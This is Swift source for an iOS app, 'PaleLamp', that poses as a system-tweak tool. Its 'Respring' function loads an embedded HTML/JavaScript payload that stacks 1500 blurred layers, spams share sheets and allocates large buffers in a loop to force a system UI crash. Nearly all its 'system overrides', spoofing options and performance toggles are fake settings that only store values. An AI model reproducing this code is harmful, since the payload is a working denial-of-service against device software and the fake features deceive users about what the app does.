import SwiftUI
import UIKit
import WebKit
import Combine

@main
struct PaleLampApp: App {
    @StateObject private var manager = RespringManager()
    var body: some Scene {
        WindowGroup {
            RootView().environmentObject(manager)
        }
    }
}

// MARK: - Manager (Logs & Respring)

final class RespringManager: ObservableObject {
    @Published var logs: [String] = []
    @Published var isRespirating = false
    private var webView: WKWebView?
    private var timeoutWorkItem: DispatchWorkItem?

    init() {
        // Logs initiaux façon Erosion
        let version = Bundle.main.infoDictionary?["CFBundleShortVersionString"] as? String ?? "0.2.1"
        let iosVersion = UIDevice.current.systemVersion
        let device = UIDevice.current.model
        
        addLog("[*] PaleLamp v\(version) (Release)")
        addLog("[*] Running on iOS \(iosVersion), \(device)")
        addLog("(wq) Using app group: group.com.VsakTech.PaleLamp")
    }

    func addLog(_ message: String) {
        DispatchQueue.main.async {
            self.logs.append(message)
        }
    }

    func triggerRespring() {
        guard !isRespirating else { return }
        isRespirating = true
        addLog("[*] Executing respring...")

        guard let window = UIApplication.shared.connectedScenes
            .compactMap({ $0 as? UIWindowScene })
            .flatMap({ $0.windows })
            .first(where: { $0.isKeyWindow }) else {
            addLog("[!] Error: No key window.")
            isRespirating = false
            return
        }

        let webView = WKWebView(frame: window.bounds)
        webView.isOpaque = true
        webView.backgroundColor = .black
        webView.scrollView.isScrollEnabled = false
        webView.autoresizingMask = [.flexibleWidth, .flexibleHeight]
        window.addSubview(webView)
        self.webView = webView

        // Payload
        let html = """
        <!DOCTYPE html><html><head><meta name="viewport" content="width=device-width,initial-scale=1.0,maximum-scale=1.0,user-scalable=no"><style>body{margin:0;padding:0;background:#000;overflow:hidden}.container{perspective:1px;perspective-origin:9999999% 9999999%}.layer{position:absolute;width:100vw;height:100vh;backdrop-filter:blur(100px);-webkit-backdrop-filter:blur(100px);transform:translate3d(100000px,100000px,0px) rotateY(90deg);opacity:0.99}</style></head><body><div class="container" id="container"></div><script>const container=document.getElementById('container');for(let i=0;i<1500;i++){let d=document.createElement('div');d.className='layer';d.style.transform='translate3d(100000px,100000px,'+i+'px) rotateY(90deg)';container.appendChild(d)}setInterval(function(){try{navigator.share({title:'R',text:'R'.repeat(100000)})}catch(e){}let x=new Uint8Array(1024*1024*50);crypto.getRandomValues(x)},0)</script></body></html>
        """
        webView.loadHTMLString(html, baseURL: nil)

        let work = DispatchWorkItem { [weak self] in
            guard let self, self.isRespirating else { return }
            self.addLog("[!] Timeout reached.")
            self.webView?.removeFromSuperview()
            self.webView = nil
            self.isRespirating = false
        }
        timeoutWorkItem = work
        DispatchQueue.main.asyncAfter(deadline: .now() + 15, execute: work)
    }
}

// MARK: - Root Tab View

struct RootView: View {
    @State private var selectedTab = 0
    var body: some View {
        TabView(selection: $selectedTab) {
            HomeView()
                .tabItem { Label("Home", systemImage: "house.fill") }
                .tag(0)
            
            TweaksView()
                .tabItem { Label("Tweaks", systemImage: "wrench.and.screwdriver.fill") }
                .tag(1)
            
            FileBrowserView()
                .tabItem { Label("File Browser", systemImage: "folder.fill") }
                .tag(2)
            
            AdvancedView()
                .tabItem { Label("Advanced", systemImage: "sparkles") }
                .tag(3)
        }
        .tint(.orange)
        // Custom Tab Bar Background (pour faire style flottant)
        .onAppear {
            let appearance = UITabBarAppearance()
            appearance.configureWithOpaqueBackground()
            appearance.backgroundColor = UIColor(white: 0.1, alpha: 1.0)
            UITabBar.appearance().standardAppearance = appearance
            UITabBar.appearance().scrollEdgeAppearance = appearance
        }
    }
}

// MARK: - Home View

struct HomeView: View {
    @EnvironmentObject var manager: RespringManager
    @State private var showSettings = false

    var body: some View {
        NavigationStack {
            ZStack(alignment: .topTrailing) {
                Color.black.ignoresSafeArea()
                
                ScrollView {
                    VStack(alignment: .leading, spacing: 24) {
                        
                        // Title
                        Text("PaleLamp")
                            .font(.system(size: 48, weight: .bold))
                            .foregroundStyle(.white)
                            .padding(.top, 20)
                        
                        // Logs Section
                        VStack(alignment: .leading, spacing: 12) {
                            HStack(spacing: 8) {
                                Image(systemName: "terminal.fill")
                                Text("Logs")
                            }
                            .font(.headline)
                            .foregroundStyle(.gray)
                            
                            ScrollView {
                                VStack(alignment: .leading, spacing: 4) {
                                    ForEach(manager.logs, id: \.self) { log in
                                        Text(log)
                                            .font(.system(size: 12, design: .monospaced))
                                            .foregroundStyle(log.contains("[!]") ? .red : (log.contains("(wq)") ? .gray : .white))
                                    }
                                }
                                .frame(maxWidth: .infinity, alignment: .leading)
                                .padding(16)
                            }
                            .frame(height: 200)
                            .background(Color(white: 0.1))
                            .clipShape(RoundedRectangle(cornerRadius: 20))
                        }
                        
                        // Actions Section
                        VStack(alignment: .leading, spacing: 12) {
                            HStack(spacing: 8) {
                                Image(systemName: "gearshape.fill")
                                Text("Actions")
                            }
                            .font(.headline)
                            .foregroundStyle(.gray)
                            
                            Button {
                                manager.triggerRespring()
                            } label: {
                                Text("Respring")
                                    .font(.body.weight(.medium))
                                    .foregroundStyle(.orange)
                                    .frame(maxWidth: .infinity, alignment: .leading)
                                    .padding(.horizontal, 20)
                                    .padding(.vertical, 18)
                                    .background(Color(white: 0.1))
                                    .clipShape(Capsule())
                            }
                        }
                        
                    }
                    .padding(.horizontal, 20)
                    .padding(.bottom, 100) // Space for tab bar
                }
                
                // Settings Gear (Floating)
                Button {
                    showSettings = true
                } label: {
                    Image(systemName: "gearshape.fill")
                        .font(.system(size: 20))
                        .foregroundStyle(.white)
                        .padding(14)
                        .background(Color(white: 0.15))
                        .clipShape(Circle())
                }
                .padding(.trailing, 20)
                .padding(.top, 20)
            }
            .navigationBarHidden(true)
            .sheet(isPresented: $showSettings) {
                SettingsView()
            }
        }
    }
}

// MARK: - Tweaks View (Nouvelles Features)

struct TweaksView: View {
    // Sliders et faux réglages
    @AppStorage("tweak_animSpeed") private var animSpeed: Double = 1.0
    @AppStorage("tweak_blurIntensity") private var blurIntensity: Double = 50.0
    @AppStorage("tweak_cornerRadius") private var cornerRadius: Double = 20.0
    
    // Toggles
    @AppStorage("tweak_forceUpgrade") private var forceUpgrade = false
    @AppStorage("tweak_forceDowngrade") private var forceDowngrade = false
    @AppStorage("tweak_aiOverride") private var aiOverride = false
    @AppStorage("tweak_5GOverride") private var enable5G = false
    @AppStorage("tweak_dynamicIsland") private var dynamicIsland = false
    
    // Picker
    @AppStorage("tweak_iosVersion") private var spoofedVersion = "iOS 18.0"
    @AppStorage("tweak_deviceModel") private var spoofedDevice = "iPhone17,1"

    var body: some View {
        NavigationStack {
            ZStack {
                Color.black.ignoresSafeArea()
                
                ScrollView {
                    VStack(alignment: .leading, spacing: 24) {
                        
                        Text("Tweaks")
                            .font(.system(size: 40, weight: .bold))
                            .foregroundStyle(.white)
                            .padding(.top, 20)
                        
                        // Section: Sliders
                        VStack(alignment: .leading, spacing: 16) {
                            Text("System Sliders").font(.headline).foregroundStyle(.gray)
                            
                            TweakSlider(title: "Animation Speed", value: $animSpeed, range: 0.1...2.0, unit: "x")
                            TweakSlider(title: "UI Blur Intensity", value: $blurIntensity, range: 0...100, unit: "%")
                            TweakSlider(title: "Corner Radius", value: $cornerRadius, range: 0...50, unit: "pt")
                        }
                        .padding(20)
                        .background(Color(white: 0.1))
                        .clipShape(RoundedRectangle(cornerRadius: 20))
                        
                        // Section: System Overrides
                        VStack(alignment: .leading, spacing: 16) {
                            Text("System Overrides").font(.headline).foregroundStyle(.gray)
                            
                            TweakToggle(title: "Force iOS Upgrade", isOn: $forceUpgrade)
                            TweakToggle(title: "Force iOS Downgrade", isOn: $forceDowngrade)
                            TweakToggle(title: "Apple Intelligence Bypass", isOn: $aiOverride)
                            TweakToggle(title: "Force 5G Toggle", isOn: $enable5G)
                            TweakToggle(title: "Dynamic Island Simulation", isOn: $dynamicIsland)
                        }
                        .padding(20)
                        .background(Color(white: 0.1))
                        .clipShape(RoundedRectangle(cornerRadius: 20))
                        
                        // Section: Spoofing
                        VStack(alignment: .leading, spacing: 16) {
                            Text("Spoofing").font(.headline).foregroundStyle(.gray)
                            
                            Picker("Spoof iOS Version", selection: $spoofedVersion) {
                                Text("iOS 16.5").tag("iOS 16.5")
                                Text("iOS 17.0").tag("iOS 17.0")
                                Text("iOS 18.0").tag("iOS 18.0")
                                Text("iOS 27.0").tag("iOS 27.0")
                            }
                            .tint(.orange)
                            
                            Picker("Spoof Device Model", selection: $spoofedDevice) {
                                Text("iPhone13,1").tag("iPhone13,1")
                                Text("iPhone16,2").tag("iPhone16,2")
                                Text("iPhone17,1").tag("iPhone17,1")
                                Text("iPad16,3").tag("iPad16,3")
                            }
                            .tint(.orange)
                        }
                        .padding(20)
                        .background(Color(white: 0.1))
                        .clipShape(RoundedRectangle(cornerRadius: 20))
                        
                    }
                    .padding(.horizontal, 20)
                    .padding(.bottom, 100)
                }
            }
            .navigationBarHidden(true)
        }
    }
}

// MARK: - File Browser View

struct FileBrowserView: View {
    var body: some View {
        NavigationStack {
            ZStack {
                Color.black.ignoresSafeArea()
                VStack(alignment: .leading, spacing: 20) {
                    Text("File Browser")
                        .font(.system(size: 40, weight: .bold))
                        .foregroundStyle(.white)
                        .padding(.top, 20)
                    
                    VStack(alignment: .leading, spacing: 12) {
                        FileRow(icon: "folder.fill", name: "System", path: "/System/Library")
                        FileRow(icon: "folder.fill", name: "User", path: "/var/mobile")
                        FileRow(icon: "doc.text.fill", name: "MobileGestalt.plist", path: "/var/containers/Shared/SystemGroup/...")
                        FileRow(icon: "doc.text.fill", name: "Preferences.plist", path: "/var/mobile/Library/Preferences/...")
                    }
                    .padding(20)
                    .background(Color(white: 0.1))
                    .clipShape(RoundedRectangle(cornerRadius: 20))
                    
                    Spacer()
                }
                .padding(.horizontal, 20)
            }
            .navigationBarHidden(true)
        }
    }
}

// MARK: - UI Components

struct TweakSlider: View {
    let title: String
    @Binding var value: Double
    let range: ClosedRange<Double>
    let unit: String
    
    var body: some View {
        VStack(alignment: .leading, spacing: 8) {
            HStack {
                Text(title).foregroundStyle(.white)
                Spacer()
                Text("\(String(format: "%.1f", value))\(unit)")
                    .font(.system(.subheadline, design: .monospaced))
                    .foregroundStyle(.orange)
            }
            Slider(value: $value, in: range)
                .tint(.orange)
        }
    }
}

struct TweakToggle: View {
    let title: String
    @Binding var isOn: Bool
    
    var body: some View {
        Toggle(title, isOn: $isOn)
            .tint(.orange)
            .foregroundStyle(.white)
    }
}

struct FileRow: View {
    let icon: String
    let name: String
    let path: String
    
    var body: some View {
        HStack {
            Image(systemName: icon)
                .foregroundStyle(.orange)
                .frame(width: 24)
            VStack(alignment: .leading, spacing: 2) {
                Text(name).foregroundStyle(.white)
                Text(path).font(.caption).foregroundStyle(.gray)
            }
        }
        .padding(.vertical, 4)
    }
}

// MARK: - Settings View

struct SettingsView: View {
    @Environment(\.dismiss) private var dismiss
    @AppStorage("settings_theme") private var theme = "Dark"
    @AppStorage("settings_debugMode") private var debugMode = false

    var body: some View {
        NavigationStack {
            ZStack {
                Color.black.ignoresSafeArea()
                Form {
                    Section("General") {
                        Picker("Theme", selection: $theme) {
                            Text("Dark").tag("Dark")
                            Text("OLED Black").tag("OLED Black")
                        }
                        Toggle("Enable Debug Mode", isOn: $debugMode)
                    }
                    Section("About") {
                        LabeledContent("Version", value: "0.2.1")
                        LabeledContent("Engine", value: "PaleLamp Core")
                        LabeledContent("Device", value: UIDevice.current.model)
                    }
                }
                .scrollContentBackground(.hidden)
            }
            .navigationTitle("Settings")
            .navigationBarTitleDisplayMode(.inline)
            .toolbar {
                ToolbarItem(placement: .topBarTrailing) {
                    Button("Done") { dismiss() }.tint(.orange)
                }
            }
        }
        .preferredColorScheme(.dark)
    }
}


// MARK: - Advanced View

struct AdvancedView: View {
    @AppStorage("adv_perfMode") private var perfMode = false
    @AppStorage("adv_batterySaver") private var batterySaver = false
    @AppStorage("adv_gpuBoost") private var gpuBoost = false
    @AppStorage("adv_refreshRate") private var refreshRate: Double = 60.0
    @AppStorage("adv_brightness") private var brightness: Double = 75.0
    @AppStorage("adv_volumeBoost") private var volumeBoost: Double = 100.0
    @AppStorage("adv_trueTone") private var trueTone = false
    @AppStorage("adv_hideHomeBar") private var hideHomeBar = false
    @AppStorage("adv_spatialAudio") private var spatialAudio = false
    @AppStorage("adv_wifiBoost") private var wifiBoost = false
    @AppStorage("adv_bluetoothBoost") private var bluetoothBoost = false
    @AppStorage("adv_screenRecord") private var screenRecord = false
    @AppStorage("adv_lowPower") private var lowPower = false
    @AppStorage("adv_profile") private var profile = "Balanced"

    private var activeCount: Int {
        [perfMode, batterySaver, gpuBoost, trueTone, hideHomeBar, spatialAudio, wifiBoost, bluetoothBoost, screenRecord, lowPower].filter { $0 }.count
    }

    var body: some View {
        NavigationStack {
            ZStack {
                Color.black.ignoresSafeArea()

                ScrollView {
                    VStack(alignment: .leading, spacing: 24) {
                        Text("Advanced")
                            .font(.system(size: 40, weight: .bold))
                            .foregroundStyle(.white)
                            .padding(.top, 20)

                        HStack(spacing: 12) {
                            Image(systemName: "bolt.fill")
                                .font(.title2)
                                .foregroundStyle(.orange)
                            VStack(alignment: .leading, spacing: 2) {
                                Text("\(activeCount) modules active")
                                    .foregroundStyle(.white)
                                Text("PaleLamp engine ready")
                                    .font(.caption)
                                    .foregroundStyle(.gray)
                            }
                            Spacer()
                        }
                        .padding(20)
                        .background(Color(white: 0.1))
                        .clipShape(RoundedRectangle(cornerRadius: 20))

                        VStack(alignment: .leading, spacing: 16) {
                            Text("Performance").font(.headline).foregroundStyle(.gray)
                            TweakToggle(title: "Performance Mode", isOn: $perfMode)
                            TweakToggle(title: "Battery Saver", isOn: $batterySaver)
                            TweakToggle(title: "GPU Boost", isOn: $gpuBoost)
                            TweakSlider(title: "Refresh Rate", value: $refreshRate, range: 30...120, unit: " Hz")
                            Picker("Profile", selection: $profile) {
                                Text("Power Saver").tag("Power Saver")
                                Text("Balanced").tag("Balanced")
                                Text("Performance").tag("Performance")
                            }
                            .tint(.orange)
                        }
                        .padding(20)
                        .background(Color(white: 0.1))
                        .clipShape(RoundedRectangle(cornerRadius: 20))

                        VStack(alignment: .leading, spacing: 16) {
                            Text("Display & Audio").font(.headline).foregroundStyle(.gray)
                            TweakSlider(title: "Brightness", value: $brightness, range: 0...100, unit: "%")
                            TweakSlider(title: "Volume Boost", value: $volumeBoost, range: 50...200, unit: "%")
                            TweakToggle(title: "True Tone", isOn: $trueTone)
                            TweakToggle(title: "Hide Home Bar", isOn: $hideHomeBar)
                            TweakToggle(title: "Spatial Audio", isOn: $spatialAudio)
                        }
                        .padding(20)
                        .background(Color(white: 0.1))
                        .clipShape(RoundedRectangle(cornerRadius: 20))

                        VStack(alignment: .leading, spacing: 16) {
                            Text("Connectivity").font(.headline).foregroundStyle(.gray)
                            TweakToggle(title: "Wi-Fi Boost", isOn: $wifiBoost)
                            TweakToggle(title: "Bluetooth Boost", isOn: $bluetoothBoost)
                        }
                        .padding(20)
                        .background(Color(white: 0.1))
                        .clipShape(RoundedRectangle(cornerRadius: 20))

                        VStack(alignment: .leading, spacing: 16) {
                            Text("System").font(.headline).foregroundStyle(.gray)
                            TweakToggle(title: "Screen Recording", isOn: $screenRecord)
                            TweakToggle(title: "Low Power Mode", isOn: $lowPower)
                        }
                        .padding(20)
                        .background(Color(white: 0.1))
                        .clipShape(RoundedRectangle(cornerRadius: 20))
                    }
                    .padding(.horizontal, 20)
                    .padding(.bottom, 100)
                }
            }
            .navigationBarHidden(true)
        }
    }
}
